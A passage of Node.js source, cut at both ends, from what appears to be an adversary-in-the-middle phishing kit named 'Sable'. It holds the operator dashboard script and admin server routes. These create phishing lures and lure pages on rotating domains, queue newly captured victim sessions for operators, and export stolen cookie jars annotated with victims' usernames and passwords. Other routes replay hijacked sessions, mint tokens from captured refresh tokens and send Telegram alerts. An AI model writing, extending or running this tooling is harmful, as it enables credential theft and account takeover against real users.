    var gwDel = t.closest && t.closest('[data-gw-del]'); if (gwDel) {
      ev.preventDefault();
      var dg = (S.gateways || []).filter(function (x) { return x.id === gwDel.dataset.gwDel; })[0];
      return confirmModal('Delete gateway?', 'The page stops serving. Its DNS record is left in Cloudflare.', async function () {
        try { await api('/api/gateway/' + encodeURIComponent(dg.id) + '/delete', { method: 'POST' }); toast('Deleted', 'ok'); await refreshGateways(); lastSig = ''; render(true); }
        catch (e) { toast('Delete failed', 'bad', e.message); }
      });
    }
    var ca = t.closest && t.closest('[data-clear-cookies]'); if (ca) {      ev.preventDefault(); var cid = ca.dataset.clearCookies;
      return confirmModal('Clear all cookies?', 'Deletes every stored cookie snapshot for this session. Credentials and the session row stay; replays stop working until it is recaptured.', async function () {
        try {
          var r = await api('/api/session/' + encodeURIComponent(cid) + '/clear-cookies', { method: 'POST' });
          toast('Cookies cleared', 'ok', (r.snapshots || 0) + ' snapshot(s)');
          await refreshSessions(); lastSig = ''; render(true); if (S.drawer === cid) openSession(cid);
        } catch (e) { toast('Clear failed', 'bad', e.message); }
      });
    }
    var call = t.closest && t.closest('[data-clear-all]'); if (call) {
      ev.preventDefault();
      return confirmModal('Clear all cookies everywhere?', 'Wipes every stored cookie jar in this install. Sessions and credentials stay. Nothing can be replayed until it is recaptured.', async function () {
        try {
          var r = await api('/api/cookies/clear-all', { method: 'POST' });
          toast('All cookies cleared', 'ok', (r.sessions || 0) + ' session(s)');
          await refreshSessions(); lastSig = ''; render(true);
        } catch (e) { toast('Clear failed', 'bad', e.message); }
      });
    }
    var dl = t.closest && t.closest('[data-del]'); if (dl) { ev.preventDefault(); var did = dl.dataset.del; return confirmModal('Delete session?', 'Removes this capture and its jars.', async function () { try { await api('/api/session/' + encodeURIComponent(did) + '/delete', { method: 'POST' }); S.sessions = S.sessions.filter(function (s) { return s.id !== did; }); if (S.drawer === did) closeDrawer(); toast('Session deleted', 'ok'); render(); } catch (e) { toast('Delete failed', 'bad', e.message); } }); }
    var dcm = t.closest && t.closest('[data-dcmail]'); if (dcm) { ev.preventDefault(); return dcMail(dcm.dataset.dcmail); }
    var ex = t.closest && t.closest('[data-expand]');
    if (ex) { ev.preventDefault(); var ek = ex.dataset.expand; if (S.expand.has(ek)) S.expand.delete(ek); else S.expand.add(ek); lastSig = ''; return render(true); }
    var row = t.closest && t.closest('tr[data-sid]'); if (row && !t.closest('button') && !t.closest('a')) return openSession(row.dataset.sid);
    if (t.closest && t.closest('#mintBtn')) return mintModal();
    if (t.closest && t.closest('#resetClaims')) { api('/claims/reset', { method: 'POST' }).then(function () { toast('Queue reset', 'ok'); refreshClaims().then(renderClaims); }); return; }
    if (t.closest && t.closest('#copyCa')) { api('/api/ca.pem').then(function (p) { copy(p, 'CA pem copied'); }); return; }
    if (t.closest && t.closest('#refreshBtn')) { bootstrapData(); toast('Refreshed', 'ok'); return; }
    if (t.closest && t.closest('#pauseBtn')) { S.paused = !S.paused; localStorage.setItem('sable_pause', S.paused ? '1' : '0'); renderChrome(); toast(S.paused ? 'Auto-refresh paused' : 'Auto-refresh on'); return; }
    if (t.closest && t.closest('#themeBtn')) { var cur = document.documentElement.getAttribute('data-theme'); setTheme(cur === 'light' ? 'dark' : 'light'); return; }
    if (t.closest && t.closest('#avatarBtn')) return openCmdk();
    if (t.closest && t.closest('#menuBtn')) return toggleSidebar();
    if (t.closest && t.closest('#sideClose')) return closeSidebar();
    if (t.closest && t.closest('#dcBegin')) { api('/api/dc/begin', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ provider: $('#dcProv').value }) }).then(function () { toast('Flow started', 'ok'); refreshDc().then(repaint); }).catch(function (e) { toast('Begin failed', 'bad', e.message); }); return; }
    if (t.closest && t.closest('#auSave')) {
      var u = ($('#auUser').value || '').trim() || 'admin'; var p = $('#auPass').value || '';
      if (!p) { toast('Enter a password', 'warn'); return; }
      api('/api/admin/creds', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ user: u, pass: p }) })
        .then(function () { try { localStorage.setItem('sable_auth', b64(u + ':' + p)); } catch (e) {} BOOT.adminUser = u; BOOT.adminSource = 'admin.json'; lastSig = ''; render(true); var pw = $('#auPass'); if (pw) pw.value = ''; toast('Credentials updated', 'ok'); })
        .catch(function (e) { toast('Save failed', 'bad', e.message); });
      return;
    }
    if (t.closest && t.closest('#tgSave')) {
      var tc = ($('#tgChat').value || '').trim();
      var tt = ($('#tgToken').value || '').trim();
      if (!tc || !tt) { toast('Enter a chat id and bot token', 'warn'); return; }
      api('/api/admin/telegram', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ chatId: tc, token: tt }) })
        .then(function (r) { try { S.tg = { chatId: tc, token: tt, source: 'admin.json' }; } catch (e) {} refreshTelegram(); render(); toast(r && r.tested ? 'Saved — test message sent' : 'Saved — check the token/chat if no test message arrived', r && r.tested ? 'ok' : 'warn'); })
        .catch(function (e) { toast('Save failed', 'bad', e.message); });
      return;
    }
  });
  async function dcMail(sid) {
    try { var r = await api('/api/dc/mail?sid=' + encodeURIComponent(sid)); var items = r.items || r; modal('<h3>Recent mail</h3><div style="max-height:52vh;overflow:auto;margin-top:10px">' + ((items && items.length) ? items.map(function (m) { return '<div class="cookie"><b>' + escx(m.subject || '(no subject)') + '</b><br><span class="dim tiny">' + escx(m.from || '') + ' · ' + escx(String(m.date || '').slice(0, 19)) + '</span></div>'; }).join('') : '<div class="dim tiny">no messages</div>') + '</div><div class="row"><button class="btn ghost" data-close>Close</button></div>'); }
    catch (e) { toast('Mail failed', 'bad', e.message); }
  }
  document.addEventListener('change', function (ev) {
    var t = ev.target;
    if (t.id === 'autoChk') { S.autoplay = t.checked; localStorage.setItem('autoplay', S.autoplay ? '1' : '0'); toast(S.autoplay ? 'AUTO-LIVE armed' : 'AUTO-LIVE off'); render(); }
    if (t.id === 'viewerIn') { S.viewer = t.value.trim() || S.viewer; localStorage.setItem('sable_viewer', S.viewer); }
    if (t.id === 'fPhish') { S.f.phishlet = t.value; render(); }
    if (t.id === 'fReady') { S.f.ready = t.checked; render(); }
    if (t.id === 'fCreds') { S.f.creds = t.checked; render(); }
    if (t.id === 'fNoise') { S.f.noise = t.checked; render(); }
    if (t.id === 'fSort') { S.f.sort = t.value; render(); }
  });
  document.addEventListener('input', function (ev) {
    if (ev.target.id === 'cmdkInput') return renderCmdk(ev.target.value);
    if (ev.target.id === 'globalSearch') { S.f.q = ev.target.value; if (S.view !== 'sessions') location.hash = '#/sessions'; else repaint(); }
  });
  document.addEventListener('keydown', function (ev) {
    if ((ev.metaKey || ev.ctrlKey) && ev.key.toLowerCase() === 'k') { ev.preventDefault(); return openCmdk(); }
    if (ev.key === 'Escape') { $('#cmdk').classList.remove('open'); closeDrawer(); closeModal(); }
    if (ev.target.id === 'cmdkInput') {
      if (ev.key === 'Enter') { var a = $('#cmdkRes .item.active'); if (a) runCmdk(a); }
      if (ev.key === 'ArrowDown' || ev.key === 'ArrowUp') { ev.preventDefault(); var its = $$('#cmdkRes .item'); var i = its.findIndex(function (x) { return x.classList.contains('active'); }); if (i >= 0) its[i].classList.remove('active'); var n = Math.max(0, Math.min(its.length - 1, i + (ev.key === 'ArrowDown' ? 1 : -1))); if (its[n]) { its[n].classList.add('active'); its[n].scrollIntoView({ block: 'nearest' }); } }
    }
  });
  window.addEventListener('hashchange', function () { closeSidebar(); render(); });

  // ---------------------------------------------------------------- go
  setTheme(localStorage.getItem('sable_theme') || 'dark');
  renderChrome();
  $('#refreshBtn').innerHTML = '<span class="ic">' + ic('refresh', 16) + '</span>';
  $('#menuBtn').innerHTML = '<span class="ic">' + ic('menu', 16) + '</span>';
  $('#sideClose').innerHTML = '<span class="ic">' + ic('x', 16) + '</span>';
  $('#drawerClose').innerHTML = '<span class="ic">' + ic('x', 16) + '</span>';
  $('#searchIc').innerHTML = ic('search', 16);
  $('#modal').addEventListener('click', function (e) { if (e.target.id === 'modal') closeModal(); });
  bootstrapData();
  setInterval(tick, 4000);
  setInterval(pollAutoplay, 4000);
  // Smooth drain countdown on the Burn view: recount from endsAt every second
  // without a server round-trip.
  setInterval(function () {
    if (S.view !== 'burn' || !S.burn || !S.burn.active) return;
    var left = Math.max(0, Math.ceil((S.burn.endsAt - Date.now()) / 1000));
    S.burn.secondsLeft = left;
    var el = document.getElementById('burnClock');
    if (el) el.textContent = fmtDur(left);
    if (left === 0) S.burn.safe = (S.burn.inFlight || 0) === 0;
  }, 1000);
})();
</script>
</body></html>`;
}

// ---------------------------------------------------------------- admin server

// Basic auth has no lockout of its own and the dashboard is public, so a
// password can be guessed forever. 5 misses from one IP parks it for 15 min.
const LOGIN_MAX_FAILS = Number(process.env.SABLE_LOGIN_MAX || process.env.AITM_LOGIN_MAX) || 5;
const LOGIN_BLOCK_MS = Number(process.env.SABLE_LOGIN_BLOCK_MS || process.env.AITM_LOGIN_BLOCK_MS) || 15 * 60 * 1000;
const loginFails = new Map(); // ip -> { fails, blockedUntil }
function loginIp(req) {
  const cf = req.headers['cf-connecting-ip'];
  if (typeof cf === 'string' && cf.trim()) return cf.split(',')[0].trim();
  return (req.socket && req.socket.remoteAddress) || 'unknown';
}

const admin = http.createServer(async (req, res) => {
  const u = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  // CORS by default on every admin response: the extension reads /healthz (Test)
  // and the ticket JSON, and a cross-origin read without the header is a
  // TypeError no matter the status.
  const send = (code, type, body, extra) => { res.writeHead(code, { ...cors(), 'content-type': type, 'cache-control': 'no-store', ...(extra || {}) }); res.end(body); };
  const json = (obj, code = 200) => send(code, 'application/json; charset=utf-8', JSON.stringify(obj, null, 2), cors());
  const redirect = (loc) => { res.writeHead(302, { location: loc, 'cache-control': 'no-store' }); res.end(); };

  // The browser extension is a cross-origin client: `authorization` is not a
  // simple header, so Firefox/Chrome preflight with OPTIONS and abort the fetch
  // outright if that goes unanswered. Answer it before the admin password (a
  // preflight carries no credentials) and mirror the origin on every API reply.
  function cors() {
    const origin = req.headers.origin;
    if (!origin) return {};
    return {
      'access-control-allow-origin': origin,
      'access-control-expose-headers': 'content-type',
      vary: 'origin'
    };
  }
  if (req.method === 'OPTIONS' && (u.pathname.startsWith('/api/') || u.pathname.startsWith('/rt/'))) {
    res.writeHead(204, {
      'access-control-allow-origin': req.headers.origin || '*',
      'access-control-allow-methods': 'GET, POST, OPTIONS',
      'access-control-allow-headers': 'authorization, content-type, x-sable-key',
      'access-control-max-age': '600'
    });
    return res.end();
  }
  const bodyJson = () => new Promise((resolve) => {
    const c = []; req.on('data', (d) => c.push(d));
    req.on('end', () => { try { resolve(JSON.parse(Buffer.concat(c).toString() || '{}')); } catch (e) { resolve({}); } });
  });

  if (ADMIN_PASS && u.pathname !== '/healthz' && !u.pathname.startsWith('/rt/') && !u.pathname.startsWith('/api/replay-ticket/')) {
    const ip = loginIp(req);
    const expect = 'Basic ' + Buffer.from(`${ADMIN_USER}:${ADMIN_PASS}`).toString('base64');
    // A CORRECT password always passes, even while the IP is parked. After a
    // credential change every other open tab (and every earlier fetch) still
    // presents the old header; the old code blocked the whole IP after five of
    // those misses, so the fresh tab was locked out for 15 minutes too.
    if ((req.headers.authorization || '') === expect) {
      loginFails.delete(ip);
    } else {
      const state = loginFails.get(ip);
      if (state && state.blockedUntil > Date.now()) {
        const secs = Math.ceil((state.blockedUntil - Date.now()) / 1000);
        res.writeHead(429, {
          'retry-after': String(secs),
          'content-type': 'text/plain',
          'cache-control': 'no-store'
        });
        return res.end(`too many attempts, retry in ${secs}s`);
      }
      const s = state || { fails: 0, blockedUntil: 0 };
      s.fails++;
      if (s.fails >= LOGIN_MAX_FAILS) {
        s.fails = 0;
        s.blockedUntil = Date.now() + LOGIN_BLOCK_MS;
        console.log(`${ts()} [admin] auth lockout for ${ip} (${Math.round(LOGIN_BLOCK_MS / 1000)}s)`);
      }
      loginFails.set(ip, s);
      res.writeHead(401, { 'www-authenticate': 'Basic realm="Sable", charset="UTF-8"', 'content-type': 'text/plain' });
      return res.end('auth required');
    }
    if (loginFails.size > 5000) {
      const now = Date.now();
      for (const [k, v] of loginFails) if (v.blockedUntil < now) loginFails.delete(k);
    }
  }

  // AUTO-LIVE queue.
  if (u.pathname === '/autoplay.json') {
    const viewer = String(u.searchParams.get('viewer') || 'op1').slice(0, 40);
    const freshMin = Math.min(Math.max(Number(u.searchParams.get('fresh')) || 15, 1), 720);
    const quietMs = Math.min(Math.max(Number(u.searchParams.get('quiet')) || 15, 0), 600) * 1000;
    const wantReady = u.searchParams.get('ready') !== '0';
    const cutoff = Date.now() - freshMin * 60000;
    const all = engine.listSessions(200, 0).sort((a, b) => (b.last_seen || 0) - (a.last_seen || 0));
    const out = [];
    for (const s of all) {
      if (claims.has(s.id)) continue;
      if (wantReady && !sessionReady(s.id, s.phishlet)) continue;
      const stamp = Number(s.last_seen || s.first_seen || 0);
      if (stamp < cutoff) continue;
      if (Date.now() - stamp < quietMs) continue;
      const cred = credsForMany([s.id]).get(s.id) || {};
      claims.set(s.id, { viewer, at: Date.now(), user: cred.user || '' });
      out.push({ id: s.id, host: s.host || '', user: cred.user || '', phishlet: s.phishlet, when: stamp, ready: true });
      break;
    }
    return json(out);
  }
  if (u.pathname === '/claims/reset') { const n = claims.size; claims.clear(); console.log(`${ts()} [admin] autoplay claims cleared (${n})`); return json({ cleared: n }); }
  if (u.pathname === '/api/claims.json') {
    const now = Date.now();
    for (const [id, c] of [...claims]) if (now - c.at > 10 * 60000) claims.delete(id);
    const creds = credsForMany([...claims.keys()]);
    return json([...claims].map(([id, c]) => ({ id, viewer: c.viewer, at: c.at, user: c.user || (creds.get(id) || {}).user || '' })));
  }

  if (u.pathname === '/healthz') return send(200, 'text/plain', 'ok');

  // One-time extension pairing: visiting the dashboard with ?ext=<id> stores it
  // so "Live" can hand the jar straight to the browser extension. Chrome ids are
  // 32 chars a-p; Firefox uses the gecko id from the manifest (`x@y`).
  const extParam = u.searchParams.get('ext');
  if (extParam && /^([a-p]{32}|[^@\s]+@[^@\s]+)$/.test(extParam)) {
    try { engine.db.setMeta('extId', extParam); } catch (err) { /* */ }
    extKey(); // make sure a key exists for it
    console.log(`${ts()} [admin] extension paired ${extParam}`);
  }

  // ------------------------------------------------------------- replay tickets
  // Outside the admin password on purpose: the token IS the authorisation, and
  // it only ever yields the one session's placements.
  if (u.pathname.startsWith('/rt/')) {
    const raw = decodeURIComponent(u.pathname.slice('/rt/'.length));
    const asJson = raw.endsWith('.json');
    const token = asJson ? raw.slice(0, -5) : raw;
    const sessionId = takeReplayTicket(token);
    if (!sessionId) {
      if (asJson) return send(410, 'application/json; charset=utf-8', JSON.stringify({ error: 'ticket expired' }), cors());
      return send(410, 'text/html; charset=utf-8', replayPageHtml(token, 'This replay link expired - open the session in Sable again.', null, extIdOf()), cors());
    }
    try {
      const plan = replayPlan(sessionId);
      console.log(`${ts()} [replay] ${sessionId} -> ${plan.url} (${plan.cookies.length} cookies)`);
      if (asJson) return json(plan);
      return send(200, 'text/html; charset=utf-8', replayPageHtml(token, '', plan, extIdOf()), cors());
    } catch (err) {
      if (asJson) return send(409, 'application/json; charset=utf-8', JSON.stringify({ error: err.message }), cors());
      return send(409, 'text/html; charset=utf-8', replayPageHtml(token, err.message, null, extIdOf()), cors());
    }
  }

  // ------------------------------------------------------------- JSON API
  if (u.pathname === '/api/status.json') return json({ status: engine.status(), domainExpiry: setup.domainExpiry || null, startedAt: STARTED_AT });
  if (u.pathname === '/api/burn.json') return json(engine.burnReport());
  if (u.pathname === '/api/burn/start') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try {
      const r = engine.burn({ drainMs: Number(b.drainMs) || undefined });
      console.log(`${ts()} [admin] BURN: ${r.revoked} lure(s) revoked, drain ${Math.round(r.drainMs / 1000)}s`);
      return json(r);
    } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/burn/end') {
    try { const r = engine.endBurn(); console.log(`${ts()} [admin] burn cleared`); return json(r); }
    catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/domains.json') {
    try { return json({ current: setup.baseDomain || '', zones: await domainOps.listZones(setup.cfToken) }); }
    catch (e) { return json({ current: setup.baseDomain || '', zones: [], error: e.message }); }
  }
  if (u.pathname === '/api/domain/plan') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json({ records: await domainOps.planRemove({ token: setup.cfToken, zone: b.zone, only: b.only || [], keep: b.keep || [] }) }); }
    catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/domain/remove') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json(await domainOps.removeRecords({ token: setup.cfToken, zone: b.zone, ids: b.ids || [], zoneDrop: !!b.zoneDrop })); }
    catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/domain/suggest') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json({ candidates: await domainOps.suggestDomains(b.base || b.q || 'my', { tlds: b.tlds, n: b.n }) }); }
    catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/domain/rotate') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try {
      const r = await domainOps.rotate({ domain: b.domain, cfToken: b.cfToken || setup.cfToken, proxied: b.proxied !== false, phishletDir: path.join(ROOT, 'phishlets'), dataDir: DATA });
      // The domain is only real once the process reloads; without this the running
      // engine keeps the old apex and the new admin host serves the cover. Compose
      // restarts us (`restart: unless-stopped`) after the response flushes.
      json(r);
      console.log(`${ts()} [admin] ROTATED to ${b.domain} - restarting`);
      setTimeout(() => process.exit(0), 1500);
      return;
    } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/doctor.json') {
    const ready = withReady(engine.listSessions(500, 0)).filter((s) => s.ready).length;
    return json(await domainHealth({
      baseDomain: setup.baseDomain,
      httpsPort: engine.httpsPort,
      certDir: certDir(),
      phishletDir: path.join(ROOT, 'phishlets'),
      setup,
      adminPort: ADMIN_PORT,
      readyCount: ready,
      sbEnabled: true
    }));
  }
  if (u.pathname === '/api/admin.json') return json({ user: ADMIN_USER, hasPass: !!ADMIN_PASS, source: ADMIN_PASS_SRC });
  if (u.pathname === '/api/admin/telegram') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    const chatId = String(b.chatId || '').trim();
    const token = String(b.token || '').trim();
    try {
      fs.mkdirSync(DATA, { recursive: true });
      fs.writeFileSync(ADMIN_FILE, JSON.stringify(Object.assign({}, adminFile, { telegram: { chatId, token } }), null, 2), { mode: 0o600 });
      adminFile = { ...adminFile, telegram: { chatId, token } };
      // Apply to the running engine immediately (fields are read once at boot).
      engine.telegramChatId = chatId;
      engine.telegramToken = token;
      engine.telegramEnabled = !!(chatId && token);
      let tested = false;
      if (chatId && token) {
        try { tested = !!(await sendTelegram({ chatId, token, text: '🔔 Sable: Telegram alerts connected' })).ok; } catch (e) { tested = false; }
      }
      console.log(`${ts()} [admin] telegram alerts updated (chat ${chatId ? String(chatId).slice(0, 6) + '…' : 'unset'}, test ${tested ? 'ok' : 'skipped'})`);
      return json({ ok: true, chatId, tested, source: 'admin.json' });
    } catch (e) { return json({ error: e.message }, 500); }
  }
  if (u.pathname === '/api/admin/telegram/status') return json({ chatId: engine.telegramChatId || '', token: engine.telegramToken || '', source: adminFile.telegram ? 'admin.json' : ((process.env.SABLE_TELEGRAM_TOKEN || process.env.AITM_TELEGRAM_TOKEN) ? '.env' : 'none') });
  if (u.pathname === '/api/admin/creds') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    const user = String(b.user || ADMIN_USER).trim() || 'admin';
    const pass = b.pass != null && b.pass !== '' ? String(b.pass) : ADMIN_PASS;
    try { saveAdminCreds(user, pass); } catch (e) { return json({ error: e.message }, 500); }
    console.log(`${ts()} [admin] dashboard credentials updated (user ${user})`);
    return json({ ok: true, user, source: 'admin.json' });
  }
  if (u.pathname === '/api/sessions.json') return json(sessionViews(500));
  if (u.pathname === '/api/pause.json') return json(engine.pauseReport());
  if (u.pathname === '/api/pause') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    const r = engine.pause(b.note || '');
    console.log(`${ts()} [admin] PAUSED (visitors held)`);
    return json(r);
  }
  if (u.pathname === '/api/resume') {
    engine.resume();
    console.log(`${ts()} [admin] RESUMED`);
    return json({ paused: false });
  }
  if (u.pathname === '/api/cookies/clear-all') {
    try {
      const r = engine.clearAllCookies();
      console.log(`${ts()} [admin] cleared cookies on ${r.sessions} session(s)`);
      return json(r);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname === '/api/gateways.json') return json(engine.listGateways());
  if (u.pathname === '/api/templates.json') return json(engine.listTemplates());
  if (u.pathname === '/api/templates/builtin.json') return json({ templates: engine.builtinTemplates() });
  if (u.pathname === '/api/templates/builtin/import') {
    let b = {};
    try { b = await bodyJson(); } catch (err) { /* all */ }
    try { return json(engine.importBuiltins(b && b.ids)); }
    catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/template/') && u.pathname.endsWith('.json')) {
    const id = decodeURIComponent(u.pathname.slice('/api/template/'.length, -'.json'.length));
    const t = engine.getTemplate(id);
    if (!t) return json({ error: 'unknown template' }, 404);
    return json(t);
  }
  if (u.pathname === '/api/templates/preview') {
    const b = await bodyJson();
    let html = typeof b.html === 'string' ? b.html : '';
    if (!html && b.templateId) {
      const t = engine.getTemplate(String(b.templateId));
      if (t) html = t.html;
    }
    try { return send(200, 'text/html; charset=utf-8', engine.previewTemplate(html).html); }
    catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname === '/api/gateways/new') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try {
      const g = engine.createGateway({ name: b.name, host: b.host, templateId: b.templateId, html: b.html, destMode: b.destMode, destUrl: b.destUrl, ttlMs: b.ttlMs, theme: b.theme, locale: b.locale, filename: b.filename });
      console.log(`${ts()} [admin] gateway ${g.host}`);
      // Provision straight away: a gateway whose host has no record is a dead
      // link, and it is not obvious that a separate Move is required.
      const moved = await engine.moveGateway(g.id, g.host);
      return json({ ...moved.gateway, notes: moved.notes });
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/gateway/preview/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/gateway/preview/'.length));
    const gw = engine.db.getGateway(id);
    if (!gw) return json({ error: 'unknown gateway' }, 404);
    // POST previews a draft (fields + html as typed); GET previews what is saved.
    if (req.method === 'POST') {
      const b = await bodyJson();
      try {
        const page = engine.previewGateway(id, b.html, b.vars);
        return send(200, 'text/html; charset=utf-8', page.html);
      } catch (err) { return json({ error: err.message }, 400); }
    }
    const page = engine.gatewayPage(gw);
    return send(200, 'text/html; charset=utf-8', page.html);
  }
  if (u.pathname.startsWith('/api/gateway/')) {
    const rest = u.pathname.slice('/api/gateway/'.length);
    const id = decodeURIComponent(rest.replace(/\/(delete|move|adopt)$/, ''));
    try {
      if (rest.endsWith('/delete')) { engine.deleteGateway(id); console.log(`${ts()} [admin] gateway ${id} deleted`); return json({ ok: true }); }
      if (rest.endsWith('/move')) {
        const b = await bodyJson();
        const r = await engine.moveGateway(id, b.host);
        console.log(`${ts()} [admin] gateway ${id} moved to ${b.host}: ${r.notes.join(' | ')}`);
        return json(r);
      }
      if (rest.endsWith('/adopt')) {
        const r = engine.adoptGatewayFields(id);
        console.log(`${ts()} [admin] gateway ${id} fields adopted: ${r.changed}`);
        return json(r);
      }
      const b = await bodyJson();
      engine.updateGateway(id, b);
      console.log(`${ts()} [admin] gateway ${id} saved`);
      return json({ ok: true });
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname === '/api/templates/new') {
    const b = await bodyJson();
    try { return json(engine.addTemplate({ name: b.name, html: b.html })); }
    catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/template/') && u.pathname.endsWith('/delete')) {
    const id = decodeURIComponent(u.pathname.slice('/api/template/'.length, -'/delete'.length));
    engine.deleteTemplate(id);
    return json({ ok: true });
  }
  if (u.pathname.startsWith('/api/session/') && u.pathname.endsWith('/jar.js')) {
    const id = decodeURIComponent(u.pathname.slice('/api/session/'.length, -'/jar.js'.length));
    try {
      const out = engine.exportSession(id, 'jar.js');
      const cookieCount = (engine.db.latestCookies(id) || { cookies: [] }).cookies.length;
      return json({ content: out.content, filename: out.filename, cookieCount });
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/session/') && u.pathname.endsWith('/refresh-token')) {
    const id = decodeURIComponent(u.pathname.slice('/api/session/'.length, -'/refresh-token'.length));
    try {
      const r = await engine.tokenFromRefresh(id, { tenant: u.searchParams.get('tenant') || undefined });
      console.log(`${ts()} [admin] token minted for ${id} on ${r.tenant}`);
      return json(r);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/session/') && u.pathname.endsWith('/clear-cookies')) {
    const id = decodeURIComponent(u.pathname.slice('/api/session/'.length, -'/clear-cookies'.length));
    try {
      const r = engine.clearSessionCookies(id);
      console.log(`${ts()} [admin] cleared cookies for ${id}`);
      return json(r);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/session/') && u.pathname.endsWith('/delete')) {
    const id = decodeURIComponent(u.pathname.slice('/api/session/'.length, -'/delete'.length));
    try { engine.db.deleteSession(id); return json({ ok: true, id }); } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname.startsWith('/api/session/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/session/'.length));
    const d = detailFor(id);
    if (!d) return json({ error: 'unknown session' }, 404);
    return json(d);
  }
  if (u.pathname === '/api/lures.json') return json(engine.listLures());
  if (u.pathname === '/api/phishlets.json') return json(engine.listPhishlets());
  if (u.pathname === '/api/certs.json') return json(engine.certReport());
  if (u.pathname === '/api/ca.pem') return send(200, 'application/x-pem-file', engine.caPem() || '');
  if (u.pathname === '/api/logs.json') return json(engine.requestLog(Math.min(Number(u.searchParams.get('limit')) || 200, 1000)));
  if (u.pathname === '/api/dc.json') return json(engine.dcDescribe());
  if (u.pathname === '/api/oauth.json') return json(engine.oauthDescribe());
  if (u.pathname === '/api/oauth/config') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json(engine.oauthSave(b)); } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/oauth/begin') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json(engine.oauthBegin(b)); } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/dc/begin' || u.pathname === '/api/dc/begin.json') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try { return json(engine.dcBegin(b.provider, b)); } catch (e) { return json({ error: e.message }, 400); }
  }
  if (u.pathname === '/api/dc/mail') { try { return json(engine.dcListMail(u.searchParams.get('sid'), 25)); } catch (e) { return json({ error: e.message }, 400); } }
  if (u.pathname === '/api/dc/export') {
    try {
      const e = engine.dcExport(u.searchParams.get('sid'), u.searchParams.get('format') || 'json');
      res.writeHead(200, { 'content-type': 'application/octet-stream', 'content-disposition': `attachment; filename="${e.filename}"`, 'cache-control': 'no-store' });
      return res.end(e.content);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/export/')) {
    const id = decodeURIComponent(u.pathname.slice('/api/export/'.length));
    const format = u.searchParams.get('format') || 'cookies.txt';
    try {
      const e = engine.exportSession(id, format);
      // Stamp the captured identity on the export so two victims' jars are
      // distinguishable. `#` is a comment in the Netscape cookies format and in
      // shell, so both file types stay valid.
      const cred = credsForMany([id]).get(id) || {};
      const who = String(cred.user || '').replace(/[^A-Za-z0-9@._-]+/g, '_').slice(0, 48);
      let content = e.content;
      // `#` is a comment in Netscape-cookies and in shell, but not in JavaScript:
      // a pasted snippet needs its first line to be real code.
      if (format !== 'json' && format !== 'jar.js' && (cred.user || cred.pass)) {
        content = `# user: ${cred.user || '?'}\n# pass: ${cred.pass || '(none captured)'}\n` + content;
      }
      const filename = who ? e.filename.replace(/^session-/, `session-${who}-`) : e.filename;
      const type = format === 'json' ? 'application/json'
        : format === 'jar.js' ? 'text/javascript; charset=utf-8'
          : 'text/plain; charset=utf-8';
      res.writeHead(200, { 'content-type': type, 'content-disposition': `attachment; filename="${filename}"`, 'cache-control': 'no-store' });
      return res.end(content);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname.startsWith('/api/lure/new')) {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
    try {
      const names = engine.listPhishlets().loaded.map((p) => p.name);
      const phishlet = b.phishlet || (names.includes('microsoft') ? 'microsoft' : names[0]);
      const lure = engine.createLure({
        phishlet,
        path: b.path || '/',
        label: b.label || 'admin',
        maxUses: Number(b.maxUses) > 0 ? Number(b.maxUses) : 0,
        ttlMs: Number(b.ttlMs) > 0 ? Number(b.ttlMs) : 0
      });
      console.log(`${ts()} [admin] lure created for ${phishlet}: ${lure.url}`);
      return json(lure);
    } catch (err) { return json({ error: err.message }, 400); }
  }
  if (u.pathname === '/api/lures/clear') {
    const r = engine.clearLures();
    console.log(`${ts()} [admin] cleared ${r.revoked} lure(s)`);
    return json(r);
  }
  if (u.pathname === '/api/lure/revoke') {
    const b = req.method === 'POST' ? await bodyJson() : Object.fromEntries(u.searchParams);
